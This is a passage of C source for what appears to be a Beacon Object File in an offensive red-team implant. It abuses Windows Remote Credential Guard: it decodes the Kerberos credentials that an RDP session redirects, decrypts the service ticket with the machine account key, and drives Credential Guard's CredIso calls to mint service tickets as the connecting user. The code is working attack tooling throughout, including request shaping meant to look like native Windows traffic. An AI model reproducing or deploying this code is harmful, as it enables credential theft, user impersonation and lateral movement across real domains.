                    MSVCRT$memcpy(out->key, der + oc, ol);
                    out->keyLen = ol;
                }
            }
            break;
        }
        case 0xA4: {
            //flags [4] KerberosFlags: BIT STRING (unused-bits byte + data)
            uint32_t bc = 0, bl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x03, &bc, &bl)) return FALSE;
            if (bl >= 5) {
                MSVCRT$memcpy(out->flags, der + bc + 1, 4);
                out->flagsPresent = TRUE;
            }
            break;
        }
        case 0xA6:  //starttime [6]
        case 0xA7:  //endtime [7]
        case 0xA8: {  //renew-till [8]
            uint32_t tc = 0, tl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x18, &tc, &tl)) return FALSE;
            uint8_t* dst = (tag == 0xA6) ? out->starttime : (tag == 0xA7) ? out->endtime : out->renewuntil;
            uint32_t* dstLen = (tag == 0xA6) ? &out->starttimeLen : (tag == 0xA7) ? &out->endtimeLen : &out->renewuntilLen;
            if (tl <= 15) {
                MSVCRT$memcpy(dst, der + tc, tl);
                *dstLen = tl;
            }
            break;
        }
        case 0xA9: {
            //srealm [9] GeneralString
            uint32_t sc = 0, sl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x1B, &sc, &sl)) return FALSE;
            if (sl > 0 && sl < sizeof(out->srealm)) {
                MSVCRT$memcpy(out->srealm, der + sc, sl);
                out->srealm[sl] = 0;
            }
            break;
        }
        case 0xAA:  //sname [10] PrincipalName
            if (kt_parse_principal_name(der + c, l, &out->sname)) {
                out->snamePresent = TRUE;
            }
            break;
        }
    }

    return (out->keytype != 0 && out->keyLen > 0);
}


//parse PrincipalName DER -> KERB_PRINCIPAL_NAME (alloc'd name_string list)

static BOOL kt_parse_principal_name(
    const uint8_t* der, uint32_t derLen,
    KERB_PRINCIPAL_NAME* pn)
{
    MSVCRT$memset(pn, 0, sizeof(*pn));

    uint8_t tag; uint32_t c, l, off;

    //PrincipalName SEQUENCE
    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x30) return FALSE;

    uint32_t fOff = c, fEnd = c + l;
    KERB_PRINCIPAL_NAME_name_string_Element* tail = NULL;

    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return FALSE;
        if (tag == 0xA0) {
            //name-type [0] INTEGER
            uint32_t ic = 0, il = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x02, &ic, &il) || il == 0 || il > 4) return FALSE;
            int32_t nt = 0;
            for (uint32_t i = 0; i < il; i++) nt = (nt << 8) | der[ic + i];
            pn->name_type = nt;
        } else if (tag == 0xA1) {
            //name-string [1] SEQUENCE OF GeneralString
            uint32_t sc = 0, sl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x30, &sc, &sl)) return FALSE;
            uint32_t gOff = sc, gEnd = sc + sl;
            while (gOff < gEnd) {
                uint32_t gc = 0, gl = 0;
                if (!kt_tlv(der, gEnd, &gOff, &tag, &gc, &gl)) return FALSE;
                if (tag == 0x1B && gl > 0) {
                    KERB_PRINCIPAL_NAME_name_string_Element* e =
                        (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                            sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
                    if (!e) { kt_free_principal_name(pn); return FALSE; }
                    e->value = (char*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, gl + 1);
                    if (!e->value) {
                        LocalFree(e);
                        kt_free_principal_name(pn);
                        return FALSE;
                    }
                    MSVCRT$memcpy(e->value, der + gc, gl);
                    e->value[gl] = 0;
                    if (!tail) pn->name_string = e;
                    else tail->next = e;
                    tail = e;
                }
            }
        }
    }

    return (pn->name_string != NULL);
}


//krb-error error-code peel + name (small set, operator-facing)

static int kt_krb_error_code(const uint8_t* der, uint32_t derLen)
{
    uint8_t tag; uint32_t c, l, off;

    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x7E) return -1;  //[APP 30]
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return -1;

    uint32_t fOff = c, fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return -1;
        if (tag == 0xA6) {
            //error-code [6] INTEGER
            uint32_t ic = 0, il = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x02, &ic, &il) || il == 0 || il > 4) return -1;
            int32_t code = 0;
            for (uint32_t i = 0; i < il; i++) code = (code << 8) | der[ic + i];
            return code;
        }
    }
    return -1;
}

static const char* kt_krb_err_str(int code)
{
    switch (code) {
    case 6:  return "KDC_ERR_C_PRINCIPAL_UNKNOWN";
    case 7:  return "KDC_ERR_S_PRINCIPAL_UNKNOWN (no such spn)";
    case 14: return "KDC_ERR_ETYPE_NOSUPP (the KDC would not accept the requested encryption type)";
    case 24: return "KDC_ERR_PREAUTH_FAILED";
    case 25: return "KDC_ERR_PREAUTH_REQUIRED";
    case 37: return "KRB_AP_ERR_SKEW";
    case 52: return "KRB_ERR_RESPONSE_TOO_BIG";
    case 68: return "KDC_ERR_POLICY (KDC policy refused the request)";
    default: return NULL;
    }
}


//base64 encoder (single line, standard alphabet)

static const char KT_B64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static uint32_t kt_b64_encode(const uint8_t* in, uint32_t inLen, char* out, uint32_t outCap)
{
    uint32_t pos = 0;
    for (uint32_t i = 0; i + 2 < inLen; i += 3) {
        uint32_t v = ((uint32_t)in[i] << 16) | ((uint32_t)in[i + 1] << 8) | in[i + 2];
        if (pos + 4 > outCap - 1) return 0;
        out[pos++] = KT_B64[(v >> 18) & 0x3F];
        out[pos++] = KT_B64[(v >> 12) & 0x3F];
        out[pos++] = KT_B64[(v >> 6) & 0x3F];
        out[pos++] = KT_B64[v & 0x3F];
    }
    uint32_t rem = inLen % 3;
    if (rem == 1) {
        uint32_t v = (uint32_t)in[inLen - 1] << 16;
        if (pos + 4 > outCap - 1) return 0;
        out[pos++] = KT_B64[(v >> 18) & 0x3F];
        out[pos++] = KT_B64[(v >> 12) & 0x3F];
        out[pos++] = '=';
        out[pos++] = '=';
    } else if (rem == 2) {
        uint32_t v = ((uint32_t)in[inLen - 2] << 16) | ((uint32_t)in[inLen - 1] << 8);
        if (pos + 4 > outCap - 1) return 0;
        out[pos++] = KT_B64[(v >> 18) & 0x3F];
        out[pos++] = KT_B64[(v >> 12) & 0x3F];
        out[pos++] = KT_B64[(v >> 6) & 0x3F];
        out[pos++] = '=';
    }
    out[pos] = 0;
    return pos;
}


// ============================================================
//main kerbtgs flow
// ============================================================

BOOL DgbKerbtgsFromTSCreds(
    const TSCredentials* creds,
    ULONG_PTR tssspCtxHigh,
    const wchar_t* spn,
    const wchar_t* tgsDomain,
    const wchar_t* acctRealm,
    const wchar_t* acctUser,
    const wchar_t* acctPass,
    const wchar_t* procDomain,
    const wchar_t* procUser,
    DGB_BUFFER* kirbiB64Out)
{
    DgbBufClear(kirbiB64Out);

    if (!creds || !spn || !*spn) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: creds or tgs:<spn> missing");
        return FALSE;
    }

    //spn must be svc/host form
    const wchar_t* slash = NULL;
    for (const wchar_t* p = spn; *p; p++) {
        if (*p == L'/') { slash = p; break; }
    }
    if (!slash || slash == spn || !slash[1]) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: the SPN needs svc/host form (got '%ls')", spn);
        return FALSE;
    }

    if (!creds->Credentials.value || creds->Credentials.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: the redirected credentials are empty");
        return FALSE;
    }

    //decode TSRemoteGuardCreds
    TSRemoteGuardCreds* rg = NULL;
    if (!DgbTsDecodeRemoteGuardCreds(creds->Credentials.value, creds->Credentials.length, &rg) || !rg) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not decode TSRemoteGuardCreds");
        return FALSE;
    }

    //verbose: dump every package name present (names are raw DER pointers,
    //copied bounded - never print them as NUL-terminated strings)
    if (g_dgbVerbose) {
        wchar_t nm[64];
        kt_pkg_name_copy(rg->LogonCred.PackageName.value,
                         rg->LogonCred.PackageName.length, nm, 64);
        DGB_DBG("[DGB] kerbtgs: LogonCred package='%ls' credLen=%u",
            nm, rg->LogonCred.CredBuffer.length);
        TSRemoteGuardCreds_supplementalCreds* sp = rg->SupplementalCreds;
        while (sp) {
            kt_pkg_name_copy(sp->Value.PackageName.value,
                             sp->Value.PackageName.length, nm, 64);
            DGB_DBG("[DGB] kerbtgs: supplemental package='%ls' credLen=%u",
                nm, sp->Value.CredBuffer.length);
            sp = sp->Next;
        }
    }

    //find the "Kerberos" package creds (KERB_TICKET_LOGON)
    const uint8_t* klogon = NULL;
    uint32_t klogonLen = 0;
    if (!kt_find_package_cred(rg, "Kerberos", &klogon, &klogonLen)) {
        wchar_t nm[64];
        kt_pkg_name_copy(rg->LogonCred.PackageName.value,
                         rg->LogonCred.PackageName.length, nm, 64);
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: the redirected creds contain no 'Kerberos' package "
            "(LogonCred package='%ls' - the credssp session has to negotiate "
            "kerberos; an NTLM LogonCred means kerberos to the machine account "
            "SPN was unsuccessful)", nm);
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    //the one non-verbose opener: mode + identity in play (ticket client vs
    //the auth account that only authenticates the credssp session)
    BeaconPrintf(CALLBACK_OUTPUT, "[DGB] kerbtgs: minting %ls for %ls\\%ls (auth account %ls)",
        spn, procDomain, procUser, acctUser);

    const uint8_t* svcTkt = NULL;
    const uint8_t* tgtCred = NULL;
    uint32_t svcTktLen = 0, tgtCredLen = 0;
    if (!kt_parse_ticket_logon(klogon, klogonLen, &svcTkt, &svcTktLen, &tgtCred, &tgtCredLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not parse KERB_TICKET_LOGON");
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: service ticket %u bytes, tgt krbcred %u bytes", svcTktLen, tgtCredLen);

    //peel the service ticket: etype + enc-part cipher
    int32_t svcEtype = 0;
    const uint8_t* svcCipher = NULL;
    uint32_t svcCipherLen = 0;
    const char* stage = NULL;
    if (!kt_peel_ticket_encpart(svcTkt, svcTktLen, &svcEtype, &svcCipher, &svcCipherLen, &stage)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: service ticket peel unsuccessful at stage '%s'", stage);
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    //the service (machine account) long-term key for the ticket etype.
    //key mode: use the supplied key material when the ticket etype matches
    //it. the redirected service ticket is LTK-encrypted at the KDC's etype
    //choice for the account (native client offer) - a mismatch is a hard,
    //named error
    wchar_t* acctSalt = g_ktAcctSalt;
    MSVCRT$memset(acctSalt, 0, sizeof(g_ktAcctSalt));
    DgbKrbBuildSalt(acctRealm, acctUser, acctSalt, 512);

    DGB_BUFFER svcLtk = {0};
    BOOL ltkOk = FALSE;
    if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
        int modeEtype = (g_dgbKeyMode == DGB_KEYMODE_AES128) ? 17 : 18;
        if (svcEtype != modeEtype) {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] kerbtgs: the service ticket is etype %d but the supplied key is etype %d "
                "- authenticate with the plaintext or the matching AES key",
                svcEtype, modeEtype);
            DgbTsFreeRemoteGuardCreds(rg);
            return FALSE;
        }
        DgbBufInit(&svcLtk, g_dgbKeyLen);
        DgbBufAppend(&svcLtk, g_dgbKeyBytes, g_dgbKeyLen);
        ltkOk = (svcLtk.length == g_dgbKeyLen);
        DGB_DBG("[DGB] kerbtgs: key mode - service long-term key taken from the supplied key (etype=%d len=%u)",
            svcEtype, g_dgbKeyLen);
    } else if (svcEtype == 18 || svcEtype == 17) {
        ltkOk = DgbKrbHashPassword(svcEtype, acctPass, acctSalt, 4096, &svcLtk);
    } else if (svcEtype == 23) {
        ltkOk = DgbKrbHashPassword(23, acctPass, acctSalt, 0, &svcLtk);  //md4, no salt
    } else {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: service ticket etype %d not supported", svcEtype);
    }
    if (!ltkOk) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: could not derive the service long-term key (etype=%d)", svcEtype);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&svcLtk);
        return FALSE;
    }
    DGB_DBG("[DGB] kerbtgs: service LTK derived: etype=%d keylen=%u salt='%ls'",
        svcEtype, svcLtk.length, acctSalt);

    //decrypt the service ticket enc-part (key usage 2 = AsRepTgsRep) ->
    //TGT session key
    DGB_BUFFER svcCipherBuf = {0};
    DgbBufInit(&svcCipherBuf, svcCipherLen);
    DgbBufAppend(&svcCipherBuf, svcCipher, svcCipherLen);

    DGB_BUFFER encTktDer = {0};
    if (!DgbKrbDecrypt(svcEtype, KU_AsRepTgsRep, &svcLtk, &svcCipherBuf, &encTktDer)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: service ticket decryption unsuccessful (incorrect password?)");
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&svcLtk);
        DgbBufFree(&svcCipherBuf);
        return FALSE;
    }
    DgbBufFree(&svcLtk);
    DgbBufFree(&svcCipherBuf);
    DGB_DBG("[DGB] kerbtgs: svctkt decrypt clean: %u bytes head=%02X %02X %02X %02X (want 63 = [APP 3] EncTicketPart)",
        encTktDer.length,
        encTktDer.length > 0 ? encTktDer.data[0] : 0,
        encTktDer.length > 1 ? encTktDer.data[1] : 0,
        encTktDer.length > 2 ? encTktDer.data[2] : 0,
        encTktDer.length > 3 ? encTktDer.data[3] : 0);

    KERB_ENCRYPTED_TICKET* encTkt = NULL;
    if (!DgbKrbDecodeEncryptedTicket(encTktDer.data, encTktDer.length, &encTkt) || !encTkt) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not decode the encrypted ticket");
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&encTktDer);
        return FALSE;
    }

    int32_t sessEtype = encTkt->key.keytype;
    uint8_t sessKey[32];
    uint32_t sessKeyLen = encTkt->key.keyvalue.length;
    if (sessKeyLen > sizeof(sessKey)) sessKeyLen = sizeof(sessKey);
    MSVCRT$memcpy(sessKey, encTkt->key.keyvalue.value, sessKeyLen);
    DGB_DBG("[DGB] kerbtgs: tgt session key etype=%d len=%u", sessEtype, sessKeyLen);
    DgbKrbFreeDecoded(encTkt, KERB_PDU_KerbEncryptedTicket);
    DgbBufFree(&encTktDer);

    //peel the TGT KRB-CRED: ticket raw TLV (for AP-REQ) + enc-part cipher
    KT_KRBCRED_PEEL krbcred;
    if (!kt_peel_krbcred(tgtCred, tgtCredLen, &krbcred, &stage)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: TGT KRB-CRED peel unsuccessful at stage '%s'", stage);
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    //decrypt the KRB-CRED enc-part (key usage 14 = KrbCredEncryptedPart)
    //with the TGT session key -> EncryptedKrbCredInfo
    DGB_BUFFER sessKeyBuf = {0};
    DgbBufInit(&sessKeyBuf, sessKeyLen);
    DgbBufAppend(&sessKeyBuf, sessKey, sessKeyLen);

    DGB_BUFFER krbcredCipherBuf = {0};
    DgbBufInit(&krbcredCipherBuf, krbcred.encCipherLen);
    DgbBufAppend(&krbcredCipherBuf, krbcred.encCipher, krbcred.encCipherLen);

    DGB_BUFFER encCredDer = {0};
    if (!DgbKrbDecrypt(sessEtype, KU_KrbCredEncryptedPart, &sessKeyBuf, &krbcredCipherBuf, &encCredDer)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KRB-CRED decryption unsuccessful");
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&sessKeyBuf);
        DgbBufFree(&krbcredCipherBuf);
        return FALSE;
    }
    DgbBufFree(&sessKeyBuf);
    DgbBufFree(&krbcredCipherBuf);
    DGB_DBG("[DGB] kerbtgs: krbcred decrypt clean: %u bytes head=%02X %02X %02X %02X (want 7D = [APP 29] EncKrbCredPart)",
        encCredDer.length,
        encCredDer.length > 0 ? encCredDer.data[0] : 0,
        encCredDer.length > 1 ? encCredDer.data[1] : 0,
        encCredDer.length > 2 ? encCredDer.data[2] : 0,
        encCredDer.length > 3 ? encCredDer.data[3] : 0);

    //decode the first KrbCredInfo key (the CredIso encryption key). under
    //Credential Guard this is a CG-encrypted blob, not a raw 16/32-byte
    //session key - it is passed to the CredIso calls verbatim.
    //(file-scope buffers: keeps this function's frame under the 4K chkstk
    //threshold; the BOF is single-threaded; zeroed per run)
    int32_t credisoKeyType = 0;
    uint32_t credisoKeyLen = 0;
    uint32_t tgtEndLen = 0;
    if (!kt_decode_krbcredinfo_key(encCredDer.data, encCredDer.length,
            &credisoKeyType, g_ktCiKeyBytes, &credisoKeyLen, sizeof(g_ktCiKeyBytes),
            g_ktTgtEndtime, &tgtEndLen, sizeof(g_ktTgtEndtime), &stage)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: KrbCredInfo key decode unsuccessful at stage '%s'", stage);
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&encCredDer);
        return FALSE;
    }
    DgbBufFree(&encCredDer);

    DGB_KERBISO_REMOTE_ENCRYPTION_KEY credisoKey;
    MSVCRT$memset(&credisoKey, 0, sizeof(credisoKey));
    credisoKey.KeyType = credisoKeyType;
    credisoKey.KeyValue.Length = credisoKeyLen;
    credisoKey.KeyValue.Value = g_ktCiKeyBytes;

    DGB_DBG("[DGB] kerbtgs: cred-iso key etype=%d len=%u", credisoKeyType, credisoKeyLen);

    //ktneg (experiment knob): RemoteCallKerbNegotiateVersion (0x100) - learn the
    //server's expected KerbCredIso protocol version. the reference never
    //calls it, but 26100 may gate KerbIumCreateApReqAuthenticator on
    //something version-related
#ifndef DGB_PROD
    if (g_ktNeg) {
        DGB_KERB_MES_NEG_INPUT negInput;
        MSVCRT$memset(&negInput, 0, sizeof(negInput));
        negInput.CallId = 0x100;  //RemoteCallKerbNegotiateVersion
        negInput.MaxSupportedVersion = 1;

        DGB_KERB_MES_NEG_OUTPUT* negOut = NULL;
        DGB_DBG("[DGB] kerbtgs: NegotiateVersion call (MaxSupportedVersion=1)");
        if (dgb_kerbiso_call(&negInput, (void**)&negOut, tssspCtxHigh, 30) && negOut) {
            BeaconPrintf(CALLBACK_OUTPUT,
                "[DGB] kerbtgs: NegotiateVersion: CallId=0x%X Status=0x%X VersionToUse=%u",
                negOut->CallId, negOut->Status, negOut->VersionToUse);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                "[DGB] kerbtgs: NegotiateVersion unsuccessful (no output)");
        }
        if (negOut) dgb_midl_user_free(negOut);
    }
#endif

    //ktstage:91 - the full round-4 CredIso extraction + KRB-CRED/key decode
    //completed; print the extracted lengths and stop before the TGS-REQ build
#ifndef DGB_PROD
    if (g_ktStage == 91) {
        g_ktStopped = 1;
        BeaconPrintf(CALLBACK_OUTPUT,
            "[DGB] ktstage:91 - extraction clean: svcTkt=%u tgtCred=%u credisoKeyType=%d credisoKeyLen=%u; halting before TGS-REQ build",
            svcTktLen, tgtCredLen, credisoKeyType, credisoKeyLen);
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
#endif

    // --------------------------------------------------------
    //build the TGS-REQ body (native shape: same discipline as the AS-REQ
    //hardening - canonicalized kdc-options, native etype list/order)
    // --------------------------------------------------------

    wchar_t domainW[256];
    if (tgsDomain && *tgsDomain) kt_wcopy(domainW, tgsDomain, 256);
    else kt_wcopy(domainW, procDomain, 256);

    //uppercase for the kerberos realm
    for (wchar_t* p = domainW; *p; p++) {
        if (*p >= L'a' && *p <= L'z') *p -= 32;
    }
    char domainA[256] = {0};
    {
        uint32_t i;
        for (i = 0; domainW[i] && i < sizeof(domainA) - 1; i++)
            domainA[i] = (char)domainW[i];
        domainA[i] = 0;
    }

    char svcA[64] = {0}, hostA[128] = {0};
    {
        uint32_t i;
        for (i = 0; spn + i < slash && i < sizeof(svcA) - 1; i++)
            svcA[i] = (char)spn[i];
        svcA[i] = 0;
        uint32_t j;
        for (j = 0; slash[1 + j] && j < sizeof(hostA) - 1; j++)
            hostA[j] = (char)slash[1 + j];
        hostA[j] = 0;
    }

    //KDC-REQ-BODY is a SEQUENCE; the ComputeTgsChecksum input and the [4]
    //req-body field must both carry the full SEQUENCE TLV (the reference feeds
    //asn1_encode_kerb(KERB_KDC_REQUEST_BODY_PDU) to the checksum call)
    DGB_BUFFER tgsBody = {0};
    {
        DGB_BUFFER tgsFields = {0};

        //kdc-options: forwardable | renewable | canonicalize = 0x40810000
        //(matches the reference's TGS-REQ and native windows behavior)
        uint8_t kdcOpts[4] = { 0x40, 0x81, 0x00, 0x00 };
        DgbDerEncodeBitStringTagged(&tgsFields, 0xA0, kdcOpts, 32);

        //realm [2]
        DgbDerEncodeGeneralStringTagged(&tgsFields, 0xA2, domainA);

        //sname [3] PrincipalName NT-SRV-INST - each SEQUENCE level is wrapped
        {
            DGB_BUFFER pnFields = {0};
            DgbDerEncodeIntegerTagged(&pnFields, 0xA0, 2);  //NT-SRV-INST
            DGB_BUFFER names = {0};
            DgbDerEncodeGeneralString(&names, svcA);
            DgbDerEncodeGeneralString(&names, hostA);
            //name-string [1] = SEQUENCE OF GeneralString
            DGB_BUFFER nameSeq = {0};
            DgbBufAppendByte(&nameSeq, 0x30);
            DgbBufAppendDerLen(&nameSeq, names.length);
            DgbBufAppend(&nameSeq, names.data, names.length);
            DgbBufAppendByte(&pnFields, 0xA1);
            DgbBufAppendDerLen(&pnFields, nameSeq.length);
            DgbBufAppend(&pnFields, nameSeq.data, nameSeq.length);
            //PrincipalName SEQUENCE
            DGB_BUFFER pn = {0};
            DgbBufAppendByte(&pn, 0x30);
            DgbBufAppendDerLen(&pn, pnFields.length);
            DgbBufAppend(&pn, pnFields.data, pnFields.length);
            DgbBufAppendByte(&tgsFields, 0xA3);
            DgbBufAppendDerLen(&tgsFields, pn.length);
            DgbBufAppend(&tgsFields, pn.data, pn.length);
            DgbBufFree(&pnFields);
            DgbBufFree(&nameSeq);
            DgbBufFree(&names);
            DgbBufFree(&pn);
        }

        //till [5]: native-shaped value. the reference's year-2100 placeholder
        //is never sent by real clients - default to the TGT's own end time
        //from the krbcred (verbatim GeneralizedTime bytes; what native
        //clients send and what the KDC caps the new ticket at anyway).
        //fallback: now+10h. kttill:2100 restores the legacy placeholder,
        //kttill:<15-char GeneralizedTime> overrides verbatim
        char tillZ[16];
        MSVCRT$memset(tillZ, 0, sizeof(tillZ));
#ifndef DGB_PROD
        if (g_ktTill[0]) {
            if (g_ktTill[0] == '2' && g_ktTill[1] == '1' && g_ktTill[2] == '0' &&
                g_ktTill[3] == '0' && g_ktTill[4] == 0) {
                MSVCRT$memcpy(tillZ, "21000913024805Z", 15);
            } else {
                uint32_t tl = MSVCRT$strlen(g_ktTill);
                if (tl != 15) {
                    BeaconPrintf(CALLBACK_ERROR,
                        "[DGB] kttill: the value must be '2100' or a 15-char GeneralizedTime (got '%s')",
                        g_ktTill);
                    DgbTsFreeRemoteGuardCreds(rg);
                    DgbBufFree(&tgsBody);
                    DgbBufFree(&tgsFields);
                    return FALSE;
                }
                MSVCRT$memcpy(tillZ, g_ktTill, 15);
            }
            DGB_DBG("[DGB] kerbtgs: till override '%s'", tillZ);
        } else
#endif
        if (tgtEndLen == 15) {
            MSVCRT$memcpy(tillZ, g_ktTgtEndtime, 15);
            DGB_DBG("[DGB] kerbtgs: till = TGT endtime %s", tillZ);
        } else {
            //now+10h (domain-default ticket lifetime shape)
            SYSTEMTIME st;
            MSVCRT$memset(&st, 0, sizeof(st));
            g_api.pGetSystemTime(&st);
            if (g_api.pSystemTimeToFileTime && g_api.pFileTimeToSystemTime) {
                FILETIME ft;
                ULONGLONG t;
                MSVCRT$memset(&ft, 0, sizeof(ft));
                g_api.pSystemTimeToFileTime(&st, &ft);
                t = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
                t += 10ULL * 3600ULL * 10000000ULL;
                ft.dwLowDateTime = (DWORD)(t & 0xFFFFFFFFULL);
                ft.dwHighDateTime = (DWORD)(t >> 32);
                g_api.pFileTimeToSystemTime(&ft, &st);
            }
            MSVCRT$sprintf(tillZ, "%04u%02u%02u%02u%02u%02uZ",
                st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
            DGB_DBG("[DGB] kerbtgs: till = now+10h %s", tillZ);
        }
        DgbBufAppendByte(&tgsFields, 0xA5);
        DgbBufAppendDerLen(&tgsFields, 15 + 2);
        DgbBufAppendByte(&tgsFields, 0x18);
        DgbBufAppendDerLen(&tgsFields, 15);
        DgbBufAppend(&tgsFields, (const uint8_t*)tillZ, 15);

        //nonce [7]: random positive 31-bit (Int32). never emit a constant
        //nonce: an RNG failure fails the request
        uint32_t nonce = 0;
        DgbGenRandom((uint8_t*)&nonce, sizeof(nonce));
        nonce &= 0x7FFFFFFF;
        if (!nonce) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: RNG failure (zero nonce)");
            DgbTsFreeRemoteGuardCreds(rg);
            DgbBufFree(&tgsBody);
            DgbBufFree(&tgsFields);
            return FALSE;
        }
        DgbDerEncodeIntegerTagged(&tgsFields, 0xA7, (int32_t)nonce);

        //etype [8] = SEQUENCE OF Int32: native windows 10/11/2022 list
        {
            static const int32_t nativeEtypes[] = { 18, 17, 23, 24, -135 };
            DGB_BUFFER etInts = {0};
            for (uint32_t e = 0; e < sizeof(nativeEtypes) / sizeof(nativeEtypes[0]); e++) {
                DgbDerEncodeInteger(&etInts, nativeEtypes[e]);
            }
            DGB_BUFFER etSeq = {0};
            DgbBufAppendByte(&etSeq, 0x30);
            DgbBufAppendDerLen(&etSeq, etInts.length);
            DgbBufAppend(&etSeq, etInts.data, etInts.length);
            DgbBufAppendByte(&tgsFields, 0xA8);
            DgbBufAppendDerLen(&tgsFields, etSeq.length);
            DgbBufAppend(&tgsFields, etSeq.data, etSeq.length);
            DgbBufFree(&etInts);
            DgbBufFree(&etSeq);
        }

        //KDC-REQ-BODY SEQUENCE
        DgbBufAppendByte(&tgsBody, 0x30);
        DgbBufAppendDerLen(&tgsBody, tgsFields.length);
        DgbBufAppend(&tgsBody, tgsFields.data, tgsFields.length);
        DgbBufFree(&tgsFields);
    }

    if (tgsBody.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: could not build the TGS-REQ body");
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }

    // --------------------------------------------------------
    //call 1: RemoteCallKerbComputeTgsChecksum (0x106)
    // --------------------------------------------------------

    DGB_KERBISO_ASN1_DATA reqBodyAsn1;
    MSVCRT$memset(&reqBodyAsn1, 0, sizeof(reqBodyAsn1));
    reqBodyAsn1.Pdu = 0;
    reqBodyAsn1.Length = tgsBody.length;
    reqBodyAsn1.Asn1Buffer = (char*)tgsBody.data;

    DGB_KERB_MES_CTC_INPUT ctcInput;
    MSVCRT$memset(&ctcInput, 0, sizeof(ctcInput));
    ctcInput.CallId = RemoteCallKerbComputeTgsChecksum;
    ctcInput.RequestBody = &reqBodyAsn1;
    ctcInput.Key = &credisoKey;
    //checksum type: KEYED by default, matched to the TGT session-key etype
    //(native: aes256->hmac-sha1-96-aes256(16), aes128->15, rc4->hmac-md5
    //(-138); the keyed-CTC discriminator proved the server unwraps the CG
    //blob and computes these). ktctype:<n> overrides; ktctype:7 = the
    //legacy unkeyed rsa-md5 fallback
    if (g_ktCtype) {
        ctcInput.ChecksumType = (uint32_t)g_ktCtype;
    } else if (credisoKeyType == 18) {
        ctcInput.ChecksumType = 16;
    } else if (credisoKeyType == 17) {
        ctcInput.ChecksumType = 15;
    } else if (credisoKeyType == 23) {
        ctcInput.ChecksumType = (uint32_t)-138;  //kerb_ctype_hmac_md5
    } else {
        ctcInput.ChecksumType = 7;  //unknown key etype - unkeyed md5
    }

    DGB_KERB_MES_CTC_OUTPUT* ctcOut = NULL;
    //verbose: the exact bytes being signed
    kt_dbg_hexdump("ctc-body", tgsBody.data, tgsBody.length, 0, tgsBody.length);
    //pre-flight struct dump (verbose): every pointer/length field the NDR
    //walker touches - a wild value here is what the AlignSize walk trips on
    DGB_DBG("[DGB] kerbtgs: preflight CTC: CallId=0x%X ChecksumType=0x%X",
        ctcInput.CallId, ctcInput.ChecksumType);
    DGB_DBG("[DGB] kerbtgs: preflight CTC: RequestBody=%p(Pdu=%u Len=%u Buf=%p) Key=%p(type=%d kvLen=%u kv=%p)",
        (void*)ctcInput.RequestBody, ctcInput.RequestBody->Pdu, ctcInput.RequestBody->Length,
        (void*)ctcInput.RequestBody->Asn1Buffer,
        (void*)ctcInput.Key, ctcInput.Key->KeyType, ctcInput.Key->KeyValue.Length,
        (void*)ctcInput.Key->KeyValue.Value);
    DGB_DBG("[DGB] kerbtgs: ComputeTgsChecksum invocation");
    if (KT_GATE(1, "ComputeTgsChecksum CredIso call (0x106)")) {
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }
    if (!dgb_kerbiso_call(&ctcInput, (void**)&ctcOut, tssspCtxHigh, 1)) {
        DgbTsFreeRemoteGuardCreds(rg);
        DgbBufFree(&tgsBody);
        return FALSE;
    }

    if (ctcOut->CallId != RemoteCallKerbComputeTgsChecksum || ctcOut->Status != 0 ||
